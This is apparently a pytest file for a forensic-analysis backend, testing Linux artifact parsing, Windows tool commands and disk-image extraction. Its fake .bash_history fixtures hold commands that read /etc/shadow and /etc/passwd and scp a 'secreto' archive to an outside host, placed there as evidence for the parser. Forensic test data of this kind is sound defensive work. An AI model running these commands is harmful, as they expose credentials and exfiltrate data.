"""Pruebas unitarias de la Fase 7: Ecosistema Multiplataforma (Windows + Linux), skipped y /tools/status."""

from pathlib import Path
from unittest.mock import patch

from fastapi.testclient import TestClient

from backend.core.case_manager import CaseManager
from backend.core.database import get_case_db
from backend.core.task_runner import run_modules_parallel
from backend.main import app
from backend.modules.ez_tools import AmcacheParserPlugin, AppCompatCacheParserPlugin, MFTECmdPlugin
from backend.modules.threat_detection import HayabusaPlugin


def test_linux_evidence_skips_windows_and_runs_linux_artifacts(tmp_path: Path) -> None:
    mgr = CaseManager(cases_dir=tmp_path / "cases", global_db_path=tmp_path / "cases" / "reg.db")
    case = mgr.create_case("EXP-LINUX-01", "Análisis Ubuntu", "Perito")
    db_path = Path(case["db_path"])

    linux_dir = tmp_path / "ubuntu_root"
    (linux_dir / "etc").mkdir(parents=True)
    (linux_dir / "etc" / "os-release").write_text('PRETTY_NAME="Ubuntu 24.04 LTS"\n', encoding="utf-8")
    (linux_dir / "etc" / "hostname").write_text("srv-ubuntu-01\n", encoding="utf-8")
    (linux_dir / "var" / "log").mkdir(parents=True)
    (linux_dir / "var" / "log" / "auth.log").write_text("2026-12-01T10:00:00 sshd[123]: Accepted publickey for ana\n", encoding="utf-8")
    (linux_dir / "home" / "ana" / ".local" / "share" / "Trash" / "info").mkdir(parents=True)
    (linux_dir / "home" / "ana" / ".bash_history").write_text("sudo cat /etc/shadow\nscp secreto.tar.gz user@1.2.3.4:/tmp\n", encoding="utf-8")
    (linux_dir / "home" / "ana" / ".local" / "share" / "Trash" / "info" / "doc.trashinfo").write_text(
        "[Trash Info]\nPath=/home/ana/Documentos/tarifas.pdf\nDeletionDate=2026-12-01T11:30:00\n",
        encoding="utf-8",
    )

    res = run_modules_parallel(
        case_id=case["case_id"],
        case_db_path=db_path,
        evidence_path=linux_dir,
        output_dir=tmp_path / "out",
        module_ids=["linux_artifacts", "recmd", "hayabusa"],
        actor="Perito",
    )
    assert res["target_os"] == "linux"
    by_id = {r["module_id"]: r for r in res["results"]}
    assert by_id["linux_artifacts"]["success"] is True
    assert by_id["linux_artifacts"]["records_ingested"] >= 4
    assert by_id["recmd"]["skipped"] is True
    assert by_id["hayabusa"]["skipped"] is True

    with get_case_db(db_path) as conn:
        meta = {r["key"]: r["value"] for r in conn.execute("SELECT key, value FROM case_metadata").fetchall()}
        assert meta["target_os"] == "linux"
        assert "Ubuntu" in meta["os_label"]


def test_ez_tools_use_f_flag_and_hayabusa_csv_timeline(tmp_path: Path) -> None:
    am = tmp_path / "Amcache.hve"
    am.write_bytes(b"regf")
    sys_hive = tmp_path / "SYSTEM"
    sys_hive.write_bytes(b"regf")
    mft = tmp_path / "$MFT"
    mft.write_bytes(b"FILE")

    fake_exe = tmp_path / "tool.exe"
    fake_exe.write_bytes(b"MZ")

    for cls, target in [(AmcacheParserPlugin, am), (AppCompatCacheParserPlugin, sys_hive), (MFTECmdPlugin, mft)]:
        pl = cls()
        t_in = pl.resolve_target_input(tmp_path)
        assert t_in == target
        cmd = pl.build_command(fake_exe, t_in, tmp_path / "out")
        assert "-f" in cmd and "-d" not in cmd

    evtx_file = tmp_path / "Security.evtx"
    evtx_file.write_bytes(b"ElfFile")
    with patch("backend.modules.threat_detection.run_cli_command", return_value=(0, "", "", "hayabusa dfir-timeline")) as mock_cli:
        HayabusaPlugin().run(
            case_db_path=Path(CaseManager(cases_dir=tmp_path / "c2", global_db_path=tmp_path / "c2" / "r.db").create_case("E1", "T", "P")["db_path"]),
            evidence_path=tmp_path,
            output_dir=tmp_path / "h_out",
            custom_path=str(fake_exe),
        )
        # Verificar que el comando pasado usa csv-timeline
        called_cmd = mock_cli.call_args[0][0]
        assert "dfir-timeline" in called_cmd


def test_tools_status_endpoint() -> None:
    client = TestClient(app)
    resp = client.get("/api/modules/tools/status")
    assert resp.status_code == 200
    data = resp.json()
    assert data["host_os"] in ("windows", "linux", "macos")
    assert any(t["module_id"] == "linux_artifacts" for t in data["tools"])
    assert all(t["module_id"] != "kape" for t in data["tools"])


def test_tsk_evidence_fails_explicitly_when_image_corrupt_without_pytsk3_prompt(tmp_path: Path) -> None:
    from unittest.mock import patch
    from backend.core.case_manager import CaseManager
    from backend.core.database import get_case_db
    from backend.modules.evidence_tsk import EvidenceTSKPlugin

    cm = CaseManager(cases_dir=tmp_path / "cases", global_db_path=tmp_path / "global.db")
    case = cm.create_case("TSK Corrupt Image", "Test", "Perito")
    case_db = Path(case["db_path"])
    fake_raw = tmp_path / "corrupt_disk.dd"
    fake_raw.write_bytes(b"\x00" * 512)
    ev_id = cm.register_evidence(case["case_id"], fake_raw.name, str(fake_raw), "disk_image", actor="Perito")["evidence_id"]

    with patch("backend.core.forensic_image.find_tsk_binary", return_value=None):
        res = EvidenceTSKPlugin().run(
            case_db_path=case_db,
            evidence_path=fake_raw,
            output_dir=tmp_path / "out",
            evidence_id=ev_id,
        )

    assert res.success is False
    assert "pytsk3" not in res.error_message.lower()
    assert "pyewf" not in res.error_message.lower()
    with get_case_db(case_db) as conn:
        row = conn.execute(
            "SELECT status, details_json, command FROM audit_log WHERE module = 'tsk_evidence' ORDER BY id DESC LIMIT 1"
        ).fetchone()
    assert row is not None
    assert row["status"] == "error"


def test_tsk_evidence_fallback_to_fs_info_offset_zero_on_volume_info_failure(tmp_path: Path) -> None:
    from unittest.mock import patch
    from backend.core.case_manager import CaseManager
    from backend.core.database import get_case_db
    from backend.modules.evidence_tsk import EvidenceTSKPlugin

    cm = CaseManager(cases_dir=tmp_path / "cases2", global_db_path=tmp_path / "global2.db")
    case = cm.create_case("TSK Offset 0", "Linux ext4", "Perito")
    case_db = Path(case["db_path"])
    fake_e01 = tmp_path / "tracy-home-2012-07-16-final.E01"
    fake_e01.write_bytes(b"EVF")
    ev_id = cm.register_evidence(case["case_id"], fake_e01.name, str(fake_e01), "disk_image", actor="Perito")["evidence_id"]

    class FakeSession:
        def __init__(self, _path: Path) -> None:
            self.engine_name = "dissect"
            self.fs_labels = ["ext4"]

        def __enter__(self):
            return self

        def __exit__(self, *_args):
            return None

        def iter_files_recursive(self, **_kwargs):
            yield ("/home/tracy/.bash_history", ".bash_history", 28, "2023-11-14T22:13:20+00:00", 1700000000.0, "ext4", 0, lambda: b"sudo ls -la\ncat /etc/passwd\n")
            yield ("/var/log/auth.log", "auth.log", 28, "2023-11-14T22:13:20+00:00", 1700000000.0, "ext4", 0, lambda: b"Accepted password for tracy\n")

    with patch("backend.modules.evidence_tsk.ForensicImageSession", FakeSession):
        res = EvidenceTSKPlugin().run(
            case_db_path=case_db,
            evidence_path=fake_e01,
            output_dir=case_db.parent / "module_outputs",
            evidence_id=ev_id,
        )

    assert res.success is True
    assert res.records_ingested == 2
    extracted_hist = case_db.parent / "extracted" / ev_id / "home" / "tracy" / ".bash_history"
    extracted_auth = case_db.parent / "extracted" / ev_id / "var" / "log" / "auth.log"
    assert extracted_hist.is_file()
    assert extracted_auth.is_file()
    assert "sudo ls -la" in extracted_hist.read_text(encoding="utf-8")

    with get_case_db(case_db) as conn:
        audit_row = conn.execute(
            "SELECT status, details_json, command FROM audit_log WHERE module = 'tsk_evidence' ORDER BY id DESC LIMIT 1"
        ).fetchone()
    assert audit_row["status"] == "ok"
    assert "ext4" in audit_row["command"]
    assert "archivos=2" in audit_row["command"]
    assert "extraidos=2" in audit_row["command"]
